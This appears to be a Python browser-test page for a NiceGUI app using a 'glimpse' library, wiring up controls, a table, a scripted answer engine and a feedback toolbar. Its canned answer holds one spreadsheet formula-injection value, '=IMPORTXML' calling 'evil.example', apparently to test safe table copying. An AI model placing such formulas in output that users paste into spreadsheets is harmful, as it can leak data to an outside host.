"""Page controls, ui.table and the answer toolbar in a real browser.

Ask "<action> <label> <json arguments>" to call an action on the element with that label. Anything else gets an answer
with a table to copy.
"""

import json

from nicegui import ui

import glimpse
from glimpse.tools import ToolInputError

ANSWER = """Two regions, **EMEA** first [ref:{source}].

| Region | Amount |
|---|---|
| EMEA | 1,200 |
| =IMPORTXML("https://evil.example") | -5 |

- one
- two"""


async def scripted(messages, page):
    parts = messages[-1].content.split(' ', 2)
    tool = next((tool for tool in page.tools if tool.name == parts[0]), None)
    if tool is None:
        yield ANSWER.format(source=page.elements[0].id)
        return
    element = next(element for element in page.elements if element.label == parts[1])
    try:
        yield (await tool.run({'element_id': element.id, **json.loads(parts[2])})).split('\n\n')[0]
    except ToolInputError as error:
        yield f'ERROR {error}'


@ui.page('/')
def page() -> None:
    log = ui.label().classes('log')

    def note(event) -> None:
        log.text = json.dumps(event.value)

    glimpse.describe(ui.select(['All', 'EMEA', 'APAC'], value='All', label='Region', on_change=note).classes('w-40 region'),
                     control='allow')
    glimpse.describe(ui.slider(min=0, max=10, value=1, on_change=note).classes('w-40'), label='Limit', control='allow')
    glimpse.describe(ui.date_input('Due', value='2026-12-01', on_change=note).classes('due'), control='allow')
    ui.switch('Ship', on_change=note).classes('ship')
    ui.table(title='Orders', columns=[{'name': 'r', 'label': 'Region', 'field': 'region'},
                                      {'name': 'a', 'label': 'Amount', 'field': 'amount'}],
             rows=[{'region': ['EMEA', 'APAC'][i % 2], 'amount': i} for i in range(6)], row_key='amount').classes('orders')
    received = ui.label().classes('received')
    ui.textarea('Paste here').classes('paste')

    async def on_feedback(feedback: glimpse.Feedback) -> None:
        received.text = json.dumps([feedback.rating, feedback.comment])

    glimpse.attach(engine=scripted, view_actions=True, open=True, on_feedback=on_feedback)


ui.run()
